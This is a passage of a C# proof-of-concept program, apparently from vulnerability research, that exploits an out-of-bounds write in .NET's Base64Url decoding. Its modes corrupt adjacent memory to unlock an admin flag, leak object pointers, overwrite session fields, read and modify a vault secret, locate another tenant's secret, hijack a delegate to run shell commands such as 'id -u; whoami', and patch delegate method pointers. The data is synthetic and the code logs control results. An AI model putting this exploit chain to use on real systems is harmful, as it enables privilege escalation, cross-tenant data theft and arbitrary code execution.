            if (t == 0) Console.WriteLine($"ZEROFN|t0|beforeSafe=0x{safeAddr:X}|rawAfter=0x{raw:X}|ptrLowAfter=0x{raw & 0xFF:X}|ret={ret}|wrote={wrote}");
            // control: short source leaves the pointer at the safe stub; it returns without running shellcode
            CallbackHeader h2 = default;
            CallbackHeader* hp2 = &h2;
            hp2->Callback = (delegate* unmanaged<int>)safeAddr;
            var s2 = new byte[Arm64 ? 64 : 44]; for (int i = 0; i < s2.Length; i++) s2[i] = (byte)'A';
            try
            {
                if (Arm64) Base64Url.DecodeFromUtf8(s2, new Span<byte>(hp2->Token, 47), out _, out _);
                else Base64Url.DecodeFromUtf8(s2, new Span<byte>(hp2->Token + 16, 31), out _, out _);
            }
            catch (ArgumentOutOfRangeException) { }
            ulong raw2 = System.Threading.Volatile.Read(ref *(ulong*)((byte*)hp2 + 48));
            if (raw2 == safeAddr)
            {
                int r2 = ((delegate* unmanaged<int>)raw2)();
                if (r2 == (Arm64 ? 1 : 7)) control++;
            }
        }
        bool finalExists = false; string finalContent = "";
        try { finalExists = File.Exists(path); if (finalExists) finalContent = File.ReadAllText(path).Trim(); } catch { }
        Console.WriteLine($"ZEROFN|final|exists={finalExists}|path={path}|content={finalContent}");
        Console.WriteLine($"ZEROFN|variant={variant}|arch={RuntimeInformation.ProcessArchitecture}|redirect={redirected}/{trials}|shellcodeExec={exec}/{trials}|control={control}/{trials}");
    }

    static void PrintEnv()
    {
        var corelib = typeof(object).Assembly.Location;
        Console.WriteLine($"ENV|arch={RuntimeInformation.ProcessArchitecture}|os={RuntimeInformation.OSDescription}|uid={Environment.UserName}|avx2={(X64 ? System.Runtime.Intrinsics.X86.Avx2.IsSupported.ToString() : "n/a")}|advsimd={(Arm64 ? System.Runtime.Intrinsics.Arm.AdvSimd.Arm64.IsSupported.ToString() : "n/a")}");
        Console.WriteLine($"ENV|corelib={corelib}|sha256={Sha256(corelib)}");
    }

    static void InitSession(byte* b, nint vault, string marker)
    {
        new Span<byte>(b, 224).Clear();
        *(byte**)(b + 128) = (byte*)vault;
        *(long*)(b + 120) = 64;
        *(string*)(b + 136) = "SYNTHETIC-ESC2009-VAULT-SECRET-" + marker;
        WriteCString(b, 48, 32, "SYNTHETIC-APIKEY-0001");
        WriteCString(b, 80, 32, "TENANT-A");
        *(byte*)(b + 112) = 1;
        *(byte*)(b + 113) = 0;
        *(Action<string>*)(b + 144) = SafeCallback;
        *(Action<string>*)(b + 152) = PrivilegedCallback;
        var pl = new byte[512];
        for (int i = 0; i < pl.Length; i++) pl[i] = (byte)(i & 0xFF);
        *(byte[]*)(b + 160) = pl;
        var adj = new byte[256];
        for (int i = 0; i < adj.Length; i++) adj[i] = (byte)(i & 0xFF);
        Encoding.ASCII.GetBytes("LEAKMARKER-ESC2009").CopyTo(adj.AsSpan(32));
        *(byte[]*)(b + 168) = adj;
    }

    static void SweepMode()
    {
        PrintEnv();
        Console.WriteLine($"SHAPE|src={SrcLen}|dest={DestLen}|arm64={Arm64}");
        foreach (bool chars in new[] { false, true })
        {
            int match = 0, threw = 0, done = 0;
            var observed = new System.Collections.Generic.HashSet<byte>();
            for (int v = 0; v < 256; v++)
            {
                var h = new SessionHolder();
                var src = Trigger((byte)v);
                var chs = new char[src.Length]; for (int i = 0; i < src.Length; i++) chs[i] = (char)src[i];
                OperationStatus st = OperationStatus.Done;
                fixed (SessionState* p = &h.State)
                {
                    p->Length = 0xAA;
                    try
                    {
                        if (Arm64)
                        {
                            if (chars) st = Base64Url.DecodeFromChars(chs, new Span<byte>(p->Token, 47), out _, out _);
                            else st = Base64Url.DecodeFromUtf8(src, new Span<byte>(p->Token, 47), out _, out _);
                        }
                        else
                        {
                            if (chars) st = Base64Url.DecodeFromChars(chs, new Span<byte>(p->Token + 16, 31), out _, out _);
                            else st = Base64Url.DecodeFromUtf8(src, new Span<byte>(p->Token + 16, 31), out _, out _);
                        }
                    }
                    catch (Exception ex) { threw++; st = OperationStatus.InvalidData; }
                    byte got = System.Threading.Volatile.Read(ref *(byte*)((byte*)p + 47));
                    observed.Add(got);
                    if (got == (byte)v) match++;
                    if (st == OperationStatus.Done) done++;
                }
            }
            Console.WriteLine($"SWEEP|{(chars ? "chars" : "utf8")}|match={match}/256|threw={threw}|done={done}|distinct={observed.Count}|values=[{string.Join(",", observed)}]");
        }
        foreach (var (name, srcLen, destLen, final) in new (string, int, int, bool)[] {
            ("final_false", SrcLen, DestLen, false), ("short_src", Arm64 ? 64 : 44, DestLen, true), ("dest_minus1", SrcLen, DestLen - 1, true), ("dest_plus1", SrcLen, DestLen + 1, true) })
        {
            var h = new SessionHolder();
            var s = new byte[srcLen]; for (int i = 0; i < s.Length; i++) s[i] = (byte)'A';
            fixed (SessionState* p = &h.State)
            {
                p->Length = 0xAA;
                byte* start = p->Token + (47 - destLen);
                try { var st = Base64Url.DecodeFromUtf8(s, new Span<byte>(start, destLen), out int c, out int w, final); Console.WriteLine($"CTRL|{name}|status={st}|consumed={c}|written={w}|idx={System.Threading.Volatile.Read(ref *(byte*)((byte*)p + 47))}"); }
                catch (Exception ex) { Console.WriteLine($"CTRL|{name}|ex={ex.GetType().Name}|idx={System.Threading.Volatile.Read(ref *(byte*)((byte*)p + 47))}"); }
            }
        }
    }

    static void ZeroArmMode()
    {
        PrintEnv();
        int trials = TrialCount, unlocked = 0, controlLocked = 0;
        for (int t = 0; t < trials; t++)
        {
            var h = new SessionHolder();
            fixed (SessionState* p = &h.State)
            {
                p->Length = 1; // app's Locked/denied flag: 1 = denied
                p->AdminFlag = 0;
                var src = Trigger(0); // all-A source; AVX2 writes its zero padding; AdvSimd writes decoded 0x00
                try
                {
                    if (Arm64) Base64Url.DecodeFromUtf8(src, new Span<byte>(p->Token, 47), out _, out _);
                    else Base64Url.DecodeFromUtf8(src, new Span<byte>(p->Token + 16, 31), out _, out _);
                }
                catch (ArgumentOutOfRangeException) { }
                if (System.Threading.Volatile.Read(ref *(byte*)((byte*)p + 47)) == 0) { p->AdminFlag = 1; unlocked++; }
            }
            fixed (SessionState* pc = &h.State)
            {
                pc->Length = 1; pc->AdminFlag = 0;
                var s2 = new byte[Arm64 ? 64 : 44]; for (int i = 0; i < s2.Length; i++) s2[i] = (byte)'A';
                try { if (Arm64) Base64Url.DecodeFromUtf8(s2, new Span<byte>(pc->Token, 47), out _, out _); else Base64Url.DecodeFromUtf8(s2, new Span<byte>(pc->Token + 16, 31), out _, out _); } catch (ArgumentOutOfRangeException) { }
                if (System.Threading.Volatile.Read(ref *(byte*)((byte*)pc + 47)) == 1 && pc->AdminFlag == 0) controlLocked++;
            }
        }
        Console.WriteLine($"ZEROARM|unlocked={unlocked}/{trials}|control_locked={controlLocked}/{trials}");
    }

    static void ChainMode(bool patchMethod = true)
    {
        PrintEnv();
        long trials = TrialCount;
        string cb1 = Cmd("ESC2_CMD", "echo ESC2009_CALLBACK_OK; id -u; whoami");
        string cb2cmd = Cmd("ESC2_CMD2", "echo ESC2009_METHODPTR_OK");
        int okTrigger = 0, okLeak = 0, okOverwrite = 0, okFields = 0, okRead = 0, okWrite = 0, okCallback = 0, okCrossRead = 0, okCrossWrite = 0;
        for (int t = 0; t < trials; t++)
        {
            GC.TryStartNoGCRegion(128 * 1024 * 1024);
            try
            {
                var h = new SessionHolder();
                var vault = (nint)NativeMemory.Alloc(64);
                new Span<byte>((void*)vault, 64).Clear();
                SessionHolder h2 = null;
                fixed (SessionState* p = &h.State)
                {
                    InitSession((byte*)p, vault, "A");
                    h2 = new SessionHolder();
                    h2.State.VaultSecret = "CROSS-TENANT-SECRET-" + t.ToString();
                    p->Length = 0;
                    var src = Trigger(200);
                    bool ex = false;
                    try
                    {
                        if (Arm64) Base64Url.DecodeFromUtf8(src, new Span<byte>(p->Token, 47), out _, out _);
                        else Base64Url.DecodeFromUtf8(src, new Span<byte>(p->Token + 16, 31), out _, out _);
                    }
                    catch (ArgumentOutOfRangeException) { ex = true; }
                    if (System.Threading.Volatile.Read(ref *(byte*)((byte*)p + 47)) == 200 && ex) okTrigger++;

                    if (System.Threading.Volatile.Read(ref *(byte*)((byte*)p + 47)) < 200) { Console.WriteLine($"TRIAL|{t}|no_length|len={System.Threading.Volatile.Read(ref *(byte*)((byte*)p + 47))}"); continue; }
                    var leak = new Span<byte>(p->Token, 200).ToArray();
                    ulong vaultPtrOrig = ReadU64(leak, 128);
                    ulong secretRef = ReadU64(leak, 136);
                    ulong safeRef = ReadU64(leak, 144);
                    ulong privRef = ReadU64(leak, 152);
                    ulong payloadRef = ReadU64(leak, 160);
                    if (vaultPtrOrig == (ulong)vault && secretRef != 0 && safeRef != 0 && privRef != 0) okLeak++;
                    if (t == 0) Console.WriteLine($"DBG|t0|secretRef=0x{secretRef:X}");

                    Action<string> savedPriv = h.State.PrivilegedCallback;
                    ulong safeObj = ReadU64(new ReadOnlySpan<byte>((byte*)p + 144, 8), 0);
                    ulong privObj = ReadU64(new ReadOnlySpan<byte>((byte*)p + 152, 8), 0);
                    Console.WriteLine($"DBG|t={t}|safeObj=0x{safeObj:X}|privObj=0x{privObj:X}|leakSafe=0x{safeRef:X}|leakPriv=0x{privRef:X}|privCallable={(savedPriv != null)}");
                    try { savedPriv("echo DBG_SAVEDPRIV_OK"); } catch (Exception e) { Console.WriteLine("DBG|savedPrivEX|" + e.GetType().Name + ":" + e.Message); }
                    var pay = new byte[200];
                    pay[112] = 0xAD; pay[113] = 1; pay[47] = 200;
                    WriteU64(pay, 120, 0x7FFFFFFFUL);
                    WriteU64(pay, 128, secretRef);
                    WriteU64(pay, 144, privRef);
                    Encoding.ASCII.GetBytes("ATTACKER-KEY-001").CopyTo(pay.AsSpan(48));
                    Encoding.ASCII.GetBytes("TENANT-B").CopyTo(pay.AsSpan(80));
                    var enc = Encode(pay);
                    var st = Base64Url.DecodeFromUtf8(Encoding.ASCII.GetBytes(enc), new Span<byte>(p->Token, 200), out _, out int w);
                    if (st == OperationStatus.Done && w == 200) okOverwrite++;
                    if (p->Role == 0xAD && p->AdminFlag == 1 && p->VaultCapacity == 0x7FFFFFFF && p->VaultPtr == (byte*)secretRef && CallbackIs(p, privRef)) okFields++;

                    var span = new Span<byte>((void*)p->VaultPtr, (int)p->VaultCapacity);
                    int off = RuntimeHelpers.OffsetToStringData;
                    string read = Marshal.PtrToStringUni((IntPtr)p->VaultPtr + off, 8);
                    if (read.StartsWith("SYNTHETI")) okRead++;
                    span[off] = (byte)(span[off] ^ 0x20);
                    string after = Marshal.PtrToStringUni((IntPtr)p->VaultPtr + off, 8);
                    if (after != read) okWrite++;

                    if (CallbackIs(p, privRef))
                    {
                        ulong rawNow = ReadU64(new ReadOnlySpan<byte>((byte*)p + 144, 8), 0);
                        Action<string> cbField = p->Callback;
                        Console.WriteLine("DBG|rawNow=0x" + rawNow.ToString("X") + "|cbFieldNull=" + (cbField == null));
                        try { cbField(cb1); okCallback++; }
                        catch (Exception e) { Console.WriteLine("DBG|cbInvokeEX|" + e.GetType().Name + ":" + e.Message + "|" + e.StackTrace); }
                    }
                    int found = -1;
                    fixed (char* c2 = h2.State.VaultSecret) {
                        if (t == 0) Console.WriteLine($"DBG|addr|s2=0x{(ulong)c2:X}");
                    }
                    var scan = new Span<byte>((void*)p->VaultPtr, 512 * 1024);
                    for (int i = 0; i + 40 < scan.Length; i += 2)
                    {
                        if (scan[i] == (byte)'C' && scan[i+1] == 0 && scan[i+2] == (byte)'R' && scan[i+3] == 0 && scan[i+4] == (byte)'O' && scan[i+5] == 0)
                        { found = i; break; }
                    }
                    if (found >= 0)
                    {
                        okCrossRead++;
                        scan[found] = (byte)'X';
                        string afterCross = Marshal.PtrToStringUni((IntPtr)p->VaultPtr + found, 8);
                        if (afterCross.StartsWith("X")) okCrossWrite++;
                    }
                    // method-pointer arm: restore safe callback, point vault at leaked delegate objects, patch low-level method ptr
                    p->Callback = SafeCallback;
                    p->VaultPtr = (byte*)safeRef; p->VaultCapacity = 0x7fffffff;
                    if (patchMethod)
                    {
                        var dsafe = new Span<byte>((void*)safeRef, 64);
                        var dpriv = new Span<byte>((void*)privRef, 64);
                        ulong s24 = ReadU64(dsafe, 24), s32 = ReadU64(dsafe, 32);
                        ulong p24 = ReadU64(dpriv, 24), p32 = ReadU64(dpriv, 32);
                        Console.WriteLine($"DELEGATE|24 safe=0x{s24:X} priv=0x{p24:X}|32 safe=0x{s32:X} priv=0x{p32:X}");
                        // choose the field that differs and is nonzero in privileged
                        if (p32 != 0 && s32 != p32) { WriteU64(dsafe, 32, p32); }
                        else if (p24 != 0 && s24 != p24) { WriteU64(dsafe, 24, p24); }
                        var cb2 = p->Callback;
                        cb2(cb2cmd);
                    }
                }
                GC.KeepAlive(h); GC.KeepAlive(h2);
            }
            catch (Exception ex)
            {
                Console.WriteLine($"TRIAL|{t}|EX|{ex.GetType().Name}:{ex.Message}|{ex.StackTrace}");
            }
            finally { GC.EndNoGCRegion(); }
        }
        Console.WriteLine($"CHAIN|trigger={okTrigger}/{trials}|leak={okLeak}/{trials}|overwrite={okOverwrite}/{trials}|fields={okFields}/{trials}|read={okRead}/{trials}|write={okWrite}/{trials}|callback={okCallback}/{trials}|crossRead={okCrossRead}/{trials}|crossWrite={okCrossWrite}/{trials}");
    }

    static bool CallbackIs(SessionState* p, ulong privRef) => ReadU64(new ReadOnlySpan<byte>((byte*)p + 144, 8), 0) == privRef;

    static int Main(string[] args)
    {
        string mode = args.Length > 0 ? args[0] : "probe";
        switch (mode)
        {
            case "probe": PrintEnv(); Console.WriteLine($"SHAPE|src={SrcLen}|dest={DestLen}"); break;
            case "sweep": SweepMode(); break;
            case "chain": ChainMode(); break;
            case "shelltest": ShellTestMode(); break;
            case "ptrprobe": PtrProbeMode(); break;
            case "partial": PartialMode(args.Length > 1 ? args[1] : "exploit", args.Length > 2 ? args[2] : null); break;
            case "confuse": ConfuseMode(args.Length > 1 ? args[1] : "fakedelegate"); break;
            case "shellcode": ShellCodeMode(args.Length > 1 ? args[1] : "tmp"); break;
            case "window64": Window64Mode(); break;
            case "zeroarm": ZeroArmMode(); break;
            case "zerofn": ZeroFnMode(args.Length > 1 ? args[1] : "tmp"); break;
            default: Console.WriteLine("unknown mode"); return 2;
        }
        return 0;
    }
}
